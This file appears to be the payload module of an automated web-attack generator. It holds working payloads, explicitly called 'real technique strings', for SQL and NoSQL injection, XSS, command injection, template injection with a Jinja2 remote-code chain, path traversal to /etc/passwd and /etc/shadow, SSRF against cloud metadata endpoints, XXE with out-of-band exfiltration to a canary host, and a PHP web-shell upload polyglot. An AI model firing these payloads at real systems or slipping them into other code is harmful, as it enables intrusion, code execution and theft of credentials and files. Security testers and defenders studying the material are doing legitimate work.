"""Payload families: the base sets the generator composes from.

Each family ships its probes in attack order — quiet first, loud last — and
knows what response shape proves each payload worked. The payloads are real
technique strings, not placeholders; the mutation layer (mutate.py) warps them
per situation, and the generator (generator.py) picks which families a target
actually calls for, from the code reading and the WAF profile.

Honesty rule: a family never claims success — it only names the signal to
look for. The verdict belongs to the response diff, and the runner records it.
"""
from __future__ import annotations

from dataclasses import dataclass, field

BACKENDS = ("mysql", "postgres", "mssql", "sqlite", "oracle", "mongodb", "unknown")
PLACES = ("query", "body", "json", "header", "cookie", "path")


@dataclass
class Payload:
    """One string to send, plus why and how a hit would show."""
    family: str
    vector: str          # union | boolean | time | error | stacked | dom | ...
    value: str
    signal: str          # what in the response means it landed
    backend: str = ""    # which backend flavor, when it matters
    note: str = ""

    def to_dict(self) -> dict:
        return {"family": self.family, "vector": self.vector, "value": self.value,
                "signal": self.signal, "backend": self.backend, "note": self.note}


@dataclass
class FamilyPlan:
    """The ordered battery for one family, with the context it was aimed under."""
    family: str
    payloads: list = field(default_factory=list)     # [Payload]
    aimed: dict = field(default_factory=dict)        # the situation it was built for

    def to_dict(self) -> dict:
        return {"family": self.family, "aimed": dict(self.aimed),
                "count": len(self.payloads),
                "payloads": [p.to_dict() for p in self.payloads]}


# ---------------------------------------------------------------------------
# SQL injection — flavor per backend
# ---------------------------------------------------------------------------

SQLI_BOOLEAN: dict[str, list[tuple[str, str]]] = {
    "mysql": [
        ("' OR '1'='1", "same page with the true-branch shape"),
        ("' OR '1'='2", "same page without the true-branch shape — the diff pair"),
        ("1 OR 1=1", "rows the false baseline did not return"),
        ("1' AND '1'='1", "identical to baseline, proves the quote landed"),
        ("1' AND SLEEP(0)>0 -- -", "instant answer: syntax accepted inside the quote"),
        ("' XOR SLEEP(0)>0 -- -", "instant answer from the second branch"),
    ],
    "postgres": [
        ("' OR '1'='1", "true-branch shape"),
        ("1 OR 1=1", "extra rows"),
        ("1' AND '1'='1", "quote landed"),
        ("1'; SELECT pg_sleep(0) -- -", "syntax accepted; stacked reads allowed"),
        ("' || (SELECT 'a') || '", "string concat visible in the response"),
    ],
    "mssql": [
        ("' OR '1'='1", "true-branch shape"),
        ("1 OR 1=1", "extra rows"),
        ("1'; WAITFOR DELAY '0:0:0' -- -", "syntax accepted; stacked reads allowed"),
        ("' UNION SELECT NULL-- -", "error text names column count"),
    ],
    "sqlite": [
        ("' OR '1'='1", "true-branch shape"),
        ("1 OR 1=1", "extra rows"),
        ("' UNION SELECT NULL,NULL,NULL-- -", "column-count error text"),
        ("1' AND 1=hex(randomblob(0)) -- -", "expression accepted"),
    ],
    "oracle": [
        ("' OR '1'='1", "true-branch shape"),
        ("1' AND 1=DBMS_PIPE.RECEIVE_MESSAGE('a',0) -- -", "expression accepted"),
        ("' UNION SELECT NULL FROM DUAL-- -", "column-count error text"),
    ],
    "unknown": [
        ("' OR '1'='1", "true-branch shape"),
        ("' OR '1'='2", "the diff pair that isolates the condition"),
        ("1 OR 1=1", "extra rows"),
        ("1' AND '1'='1", "quote landed"),
        ("'", "error text — quote handling leak"),
        ("\\", "backslash error — escape handling leak"),
        ("') OR ('1'='1", "parenthesized quote context"),
        ("%' OR '1'='1", "LIKE-context quote"),
    ],
}

SQLI_TIME: dict[str, list[tuple[str, str]]] = {
    "mysql": [
        ("1' AND SLEEP(4) -- -", "answer delayed ~4s; baseline must be fast"),
        ("1 AND (SELECT SLEEP(4)) -- -", "delayed answer in a numeric context"),
        ("1' AND BENCHMARK(5000000,MD5('a'))>0 -- -", "measurable slowdown, no sleep ban"),
    ],
    "postgres": [
        ("1'; SELECT pg_sleep(4) -- -", "delayed ~4s"),
        ("1' AND (SELECT count(*) FROM generate_series(1,4000000))>0 -- -", "CPU burn delay"),
    ],
    "mssql": [
        ("1'; WAITFOR DELAY '0:0:4' -- -", "delayed ~4s"),
    ],
    "sqlite": [
        ("1' AND 1=randomblob(999999999) -- -", "memory-heavy delay"),
    ],
    "unknown": [
        ("1' AND SLEEP(4) -- -", "MySQL-flavor delay"),
        ("1'; SELECT pg_sleep(4) -- -", "PostgreSQL-flavor delay"),
        ("1'; WAITFOR DELAY '0:0:4' -- -", "MSSQL-flavor delay"),
    ],
}

SQLI_UNION = [
    ("' UNION SELECT NULL-- -", "column count: error shifts or page renders"),
    ("' UNION SELECT NULL,NULL-- -", "two columns"),
    ("' UNION SELECT NULL,NULL,NULL-- -", "three columns"),
    ("' UNION SELECT NULL,NULL,NULL,NULL-- -", "four columns"),
    ("' UNION SELECT 'saqr-canary',NULL,NULL-- -", "canary echoed: read confirmed"),
    ("' UNION SELECT table_name,NULL,NULL FROM information_schema.tables-- -",
     "schema names appear: full read"),
]

SQLI_ERROR = [
    ("'", "driver error text — names the backend"),
    ("'", "second quote — pairing behavior"),
    ("1'", "numeric-context error"),
    ("' AND extractvalue(1,concat(0x7e,(SELECT version()))) -- -",
     "MySQL XPath error carries the version"),
    ("' AND 1=CAST((SELECT version()) AS int) -- -",
     "PostgreSQL cast error carries the version"),
    ("' AND 1=CONVERT(int,(SELECT @@version)) -- -",
     "MSSQL convert error carries the version"),
]

SQLI_NOSQL: list[tuple[str, str]] = [
    ('{"$ne": null}', "records the true query would not return"),
    ('{"$gt": ""}', "same shape, different operator"),
    ('{"$regex": ".*"}', "all documents match"),
    ('{"$where": "1==1"}', "JS-eval accepted: server-side $where"),
    ("'||'1'=='", "string-concat operator injection in a JSON/URL body"),
    ("[$ne]=1", "bracket operator encoding for query strings"),
    ('{"$exists": true}', "shape accepted where strict parsers reject"),
]


def _family_sqli(backend: str, want_union: bool = True) -> list[Payload]:
    out: list[Payload] = []
    for payload, signal in SQLI_BOOLEAN.get(backend, SQLI_BOOLEAN["unknown"]):
        out.append(Payload("sqli", "boolean", payload, signal, backend=backend))
    for payload, signal in SQLI_TIME.get(backend, SQLI_TIME["unknown"]):
        out.append(Payload("sqli", "time", payload, signal, backend=backend))
    if want_union:
        for payload, signal in SQLI_UNION:
            out.append(Payload("sqli", "union", payload, signal, backend=backend))
    for payload, signal in SQLI_ERROR:
        out.append(Payload("sqli", "error", payload, signal, backend=backend))
    return out


def _family_nosqli() -> list[Payload]:
    return [Payload("nosqli", "operator", val, sig) for val, sig in SQLI_NOSQL]


# ---------------------------------------------------------------------------
# XSS — reflected shapes by context
# ---------------------------------------------------------------------------

XSS_PROBES: list[tuple[str, str, str]] = [
    # (payload, html context it assumes, signal)
    ("saqr-xss-canary", "any", "canary echoed back verbatim: reflection confirmed"),
    ('"><svg/onload=alert(1)>', "into an attribute, quote closed by payload",
     "reflected verbatim unencoded: attribute breakout"),
    ("'><script>alert(1)</script>", "into an attribute or tag text",
     "script survives encoding rules"),
    ("<img src=x onerror=alert(1)>", "tag context",
     "img event handler reflected"),
    ("<svg><animate onbegin=alert(1) attributeName=x>",
     "tag context, script filtered", "svg event survives"),
    ("<details open ontoggle=alert(1)>", "tag context", "details ontoggle fires"),
    ("<body onload=alert(1)>", "tag context", "body handler reflected"),
    ("<iframe srcdoc='<script>alert(1)</script>'>", "tag context",
     "srcdoc smuggling"),
    ("javascript:alert(1)", "href/action attribute", "href scheme executed"),
    ("<a href='javascript:alert(1)'>x</a>", "link injection", "anchor scheme"),
    ("</script><script>alert(1)</script>", "inside a script block",
     "script-block breakout"),
    ("</textarea></script><svg onload=alert(1)>", "textarea/script raw text",
     "raw-text element breakout"),
    ("{{7*7}}", "template context (client or server)", "49 renders: template engine live"),
    ("${7*7}", "JS template literal or EL", "49 renders"),
    ("<%= 7*7 %>", "ERB/EJS context", "49 renders"),
    ("<scr<script>ipt>alert(1)</script>", "filter strips one script tag",
     "reassembly bypasses the strip"),
    ("<img src=x onerror=alert(1) ", "truncated tags", "repair logic completes the tag"),
    ("'><svg onload=alert&#40;1&#41;>", "entity-encoded filters", "entity bypass"),
    ("<svg><script>alert&lpar;1&rpar;</script>", "paren filters", "named-entity bypass"),
    ("\\x3csvg onload=alert(1)\\x3e", "JSON-embedded HTML", "escape interpretation"),
    ("<math><mtext><table><mglyph><style><!--</style><img src=x onerror=alert(1)>",
     "mutation XSS, parser diff", "mXSS reparse fires"),
    ("<noscript><p title='</noscript><img src=x onerror=alert(1)>'>",
     "noscript/with-scripting parser diff", "mXSS via noscript"),
]

DOM_SINK_SIGNATURES: list[tuple[str, str]] = [
    ("location.hash", "hash flows into a sink: DOM payload via #"),
    ("location.search", "query flows into a DOM sink"),
    ("document.write", "direct HTML sink"),
    ("innerHTML", "HTML sink assignment"),
    ("eval(", "JS eval sink"),
    ("setTimeout(STRING", "string-timer sink"),
    ("postMessage", "cross-window message consumed"),
    ("window.name", "name-based flow"),
]


def _family_xss(dom_hints: bool = True) -> list[Payload]:
    out = [Payload("xss", ctx, val, sig) for val, ctx, sig in XSS_PROBES]
    if dom_hints:
        for sink, sig in DOM_SINK_SIGNATURES:
            out.append(Payload("xss", "dom-audit", sink, sig,
                               note="audit the client code, not the response"))
    return out


# ---------------------------------------------------------------------------
# Command injection
# ---------------------------------------------------------------------------

CMDI_PROBES: list[tuple[str, str]] = [
    ("; id", "uid= line in the response"),
    ("| id", "piped output visible"),
    ("&& id", "chained output visible"),
    ("`id`", "backtick substitution rendered"),
    ("$(id)", "substitution rendered"),
    (";id #", "comment-trimmed chain"),
    ("\nid\n", "newline-separated chain"),
    ("%0aid%0a", "URL-encoded newline chain"),
    ("; id ;", "padded chain"),
    ("& id", "backgrounded output visible"),
    ("|| id", "or-branch output on failure"),
    ("; ping -c 4 saqr-cmd-canary.example", "DNS beacon to the canary zone"),
    ("; curl http://saqr-cmd-canary.example/", "HTTP beacon"),
    ("a);id;", "quote-paired context"),
    ("'; id ;'", "quote context"),
    ('"; id ;"', "double-quote context"),
    ("$( sleep 4 )", "timing delta only"),
    ("`sleep 4`", "timing delta, backtick flavor"),
    ("| ping -n 4 127.0.0.1", "Windows flavor timing"),
    ("; whoami", "username echo"),
    ("; cat /etc/passwd", "file read on unix"),
    ("; type C:\\Windows\\win.ini", "file read on windows"),
]


def _family_cmdi(os_hint: str = "unix") -> list[Payload]:
    order = {"unix": ["; id", "| id", "&& id", "`id`", "$(id)", ";id #", "\nid\n",
                      "%0aid%0a", "; id ;", "& id", "|| id"],
             "windows": ["& whoami", "| whoami", "&& whoami", "%0awhoami%0a"],
             "unknown": ["; id", "| id", "&& id", "`id`", "$(id)", "& whoami", "| whoami"]}
    ordered = order.get(os_hint, order["unknown"])
    seen, out = set(), [Payload("cmdi", "exec", v, s, note=f"os hint: {os_hint}")
                        for v, s in CMDI_PROBES if v in ordered]
    for v, s in CMDI_PROBES:
        if v not in ordered and v not in seen:
            seen.add(v)
            out.append(Payload("cmdi", "exec", v, s))
    return out


# ---------------------------------------------------------------------------
# SSTI — engine detection then escalation
# ---------------------------------------------------------------------------

SSTI_PROBES: list[tuple[str, str, str]] = [
    ("{{7*7}}", "49", "jinja2/twig family"),
    ("${7*7}", "49", "freemarker/velocity/mako family"),
    ("<%= 7*7 %>", "49", "erb/ejs family"),
    ("#{7*7}", "49", "ruby/thymeleaf family"),
    ("{{7*'7'}}", "7777777", "jinja2 (python types) vs twig (repeat)"),
    ("{{7*'7'|safe}}", "7777777", "jinja2 with safe filter"),
    ("${{7*7}}", "49", "thymeleaf bracket context"),
    ("{{constructor.constructor('return 1')()}}", "1", "client-side template escape"),
    ("{{7*7}}${7*7}<%= 7*7 %>#{7*7}", "multiple 49s", "which engine answers"),
    ("{{self.__init__.__globals__.__builtins__.__import__('os').popen('id').read()}}",
     "uid=", "jinja2 RCE"),
    ("{{config}}", "config dump", "flask config exposure"),
    ("{{''.__class__.__mro__[2].__subclasses__()}}", "class list", "python obj chain"),
    ("<#assign x=7*7>${x}", "49", "freemarker RCE path"),
    ("{{ 7*7 }}", "49 (spaced)", "space-tolerant engine"),
]


def _family_ssti(engine_hint: str = "") -> list[Payload]:
    out = [Payload("ssti", "detect", v, s, backend=e, note=f"engine hint: {e}")
           for v, s, e in SSTI_PROBES]
    return out


# ---------------------------------------------------------------------------
# Path traversal / LFI
# ---------------------------------------------------------------------------

TRAVERSAL_TARGETS_UNIX = [
    "/etc/passwd", "/etc/hostname", "/proc/self/environ", "/proc/self/cmdline",
    "/etc/shadow", "/root/.bashrc",
]
TRAVERSAL_TARGETS_WIN = [
    "C:\\Windows\\win.ini", "C:\\Windows\\system.ini", "C:\\boot.ini",
]
TRAVERSAL_SHAPES = [
    "{t}", "..{d}{f}", "....//....//{p}", "%2e%2e%2f{f}", "%2e%2e/{f}",
    "..%2f{f}", "..%252f{f}", "%2e%2e%252f{f}", "....\\\\{p}",
    "..\\..\\{f}", "%c0%ae%c0%ae/{f}", "..;/admin/{f}", "...." + chr(92) + "//{p}",
    "{d}{d}{d}{f}", "/var/log/{n}", "php://filter/convert.base64-encode/resource={p}",
    "file://{p}", "php://input", "data://text/plain,saqr-lfi-canary",
]


def _family_traversal(os_hint: str = "unix", depth: int = 6) -> list[Payload]:
    targets = (TRAVERSAL_TARGETS_UNIX if os_hint != "windows"
               else TRAVERSAL_TARGETS_WIN)
    out: list[Payload] = []
    for t in targets[:4]:
        prefix = t.lstrip("/\\")
        fname = t.split("/")[-1].split("\\")[-1]
        for shape in TRAVERSAL_SHAPES:
            val = (shape.replace("{t}", t).replace("{p}", prefix)
                   .replace("{f}", fname)
                   .replace("{d}", "../" if os_hint != "windows" else "..\\")
                   .replace("{n}", "auth.log"))
            val = val.replace("....//", "../" * depth)
            sig = ("root:/ line" if t.endswith("passwd")
                   else "file bytes returned where baseline returned none")
            out.append(Payload("traversal", "lfi", val, sig, note=f"os: {os_hint}"))
    return out


# ---------------------------------------------------------------------------
# SSRF
# ---------------------------------------------------------------------------

SSRF_TARGETS = [
    ("http://127.0.0.1/", "loopback HTTP answered"),
    ("http://localhost/", "loopback via name"),
    ("http://169.254.169.254/latest/meta-data/", "AWS metadata answered"),
    ("http://169.254.169.254/metadata/v1/", "DigitalOcean metadata"),
    ("http://metadata.google.internal/computeMetadata/v1/", "GCP metadata"),
    ("http://100.100.100.200/latest/meta-data/", "Alibaba metadata"),
    ("http://[::1]/", "IPv6 loopback"),
    ("http://0x7f000001/", "hex loopback encoding"),
    ("http://2130706433/", "decimal loopback encoding"),
    ("http://017700000001/", "octal loopback encoding"),
    ("file:///etc/passwd", "file scheme honored"),
    ("gopher://127.0.0.1:6379/_INFO", "gopher reaches redis"),
    ("dict://127.0.0.1:6379/INFO", "dict scheme reaches redis"),
    ("http://internal.saqr-canary.invalid/", "DNS beacon from the server"),
    ("http://127.0.0.1:8080/", "internal service port answered"),
    ("http://127.0.0.1:3306/", "internal db port answers/error shapes"),
    ("%0d%0aX-Injected:%20saqr%0d%0a", "header smuggling through the fetch"),
]


def _family_ssrf() -> list[Payload]:
    return [Payload("ssrf", "fetch", v, s) for v, s in SSRF_TARGETS]


# ---------------------------------------------------------------------------
# XXE
# ---------------------------------------------------------------------------

XXE_PROBES: list[tuple[str, str]] = [
    ('<?xml version="1.0"?><!DOCTYPE r [<!ENTITY x SYSTEM "file:///etc/passwd">]><r>&x;</r>',
     "passwd lines inside the XML answer"),
    ('<?xml version="1.0"?><!DOCTYPE r [<!ENTITY x SYSTEM "php://filter/convert.base64-encode/resource=/etc/passwd">]><r>&x;</r>',
     "base64 body: php filter honored"),
    ('<?xml version="1.0"?><!DOCTYPE r SYSTEM "http://saqr-xxe-canary.invalid/x.dtd"><r/>',
     "DNS beacon: external DTD fetch"),
    ('<?xml version="1.0"?><!DOCTYPE r [<!ENTITY % a SYSTEM "file:///etc/passwd"><!ENTITY % b "<!ENTITY x SYSTEM &#39;http://saqr-xxe-canary.invalid/?%a;&#39;>">%b;%x;]><r/>',
     "OOB exfil beacon carries file contents"),
    ('<?xml version="1.0"?><!DOCTYPE r [<!ENTITY x "saqr-xxe-canary">]><r>&x;</r>',
     "canary echoed: entities are parsed at all"),
]


def _family_xxe() -> list[Payload]:
    return [Payload("xxe", "parse", v, s) for v, s in XXE_PROBES]


# ---------------------------------------------------------------------------
# Open redirect / header injection / CRLF
# ---------------------------------------------------------------------------

REDIRECT_PROBES: list[tuple[str, str]] = [
    ("https://saqr-canary.example", "Location header points at the canary"),
    ("//saqr-canary.example", "protocol-relative redirect honored"),
    ("https://example.com.saqr-canary.example", "suffix confusion honored"),
    ("https://example.com@saqr-canary.example", "authority confusion honored"),
    ("https://example.com%40saqr-canary.example", "encoded @ honored"),
    ("https:saqr-canary.example", "schemeless honored"),
    ("\\/\\/saqr-canary.example", "escaped slashes honored"),
    ("https://example.com/../saqr-canary.example", "dot-segment honored"),
    ("https://example.com?next=https://saqr-canary.example", "param passthrough honored"),
    ("https://saqr-canary.example#example.com", "fragment masking honored"),
]

HEADER_PROBES: list[tuple[str, str]] = [
    ("saqr%0d%0aX-Saqr-Canary:%201", "canary header appears in the answer"),
    ("saqr%250d%250aX-Saqr-Canary:%201", "double-encoded CRLF decoded late"),
    ("saqr%0aX-Saqr-Canary:%201", "LF-only honored"),
]


def _family_redirect() -> list[Payload]:
    return [Payload("openredirect", "url", v, s) for v, s in REDIRECT_PROBES]


def _family_headeri() -> list[Payload]:
    return [Payload("headeri", "crlf", v, s) for v, s in HEADER_PROBES]


# ---------------------------------------------------------------------------
# Upload / deserialization / LDAP
# ---------------------------------------------------------------------------

UPLOAD_PROBES: list[tuple[str, str]] = [
    ("saqr.png.php", "stored where the response names it; extension kept"),
    ("saqr.php.png", "double extension kept and served as php"),
    ("saqr.png%00.php", "null-byte split honored"),
    ("saqr.phtml", "phtml honored"),
    ("saqr.png.php5", "php5 honored"),
    ("saqr.svg", "svg stored: script inside svg executes on view"),
    ("saqr.png\x00.php", "raw null split"),
    ("GIF89a<?php system($_GET['c']); ?>", "polyglot stored as image, parsed as php"),
]


def _family_upload() -> list[Payload]:
    return [Payload("upload", "filename", v, s) for v, s in UPLOAD_PROBES]


DESER_PROBES: list[tuple[str, str]] = [
    ('O:8:"SaqrCanary":0:{}', "class mentioned in an error: unserialize live"),
    ("saqr-deser-canary", "echo: the value reaches a deserializer"),
    (r"\x80\x04\x95saqr", "pickle header accepted"),
    ("rO0ABXNyAB", "base64 java header accepted"),
]


def _family_deser() -> list[Payload]:
    return [Payload("deserialization", "probe", v, s) for v, s in DESER_PROBES]


LDAP_PROBES: list[tuple[str, str]] = [
    ("*", "wildcard returns more entries than baseline"),
    ("*)(uid=*))(|uid=*", "filter breakout accepted"),
    ("*)(objectClass=*", "filter termininated early"),
    ("*()|&'", "error text names ldap shapes"),
]


def _family_ldap() -> list[Payload]:
    return [Payload("ldap", "filter", v, s) for v, s in LDAP_PROBES]


FAMILY_BUILDERS = {
    "sqli": _family_sqli,
    "nosqli": lambda **kw: _family_nosqli(),
    "xss": _family_xss,
    "cmdi": _family_cmdi,
    "ssti": _family_ssti,
    "traversal": _family_traversal,
    "ssrf": lambda **kw: _family_ssrf(),
    "xxe": lambda **kw: _family_xxe(),
    "openredirect": lambda **kw: _family_redirect(),
    "headeri": lambda **kw: _family_headeri(),
    "upload": lambda **kw: _family_upload(),
    "deserialization": lambda **kw: _family_deser(),
    "ldap": lambda **kw: _family_ldap(),
}

FAMILY_NAMES = tuple(sorted(FAMILY_BUILDERS))
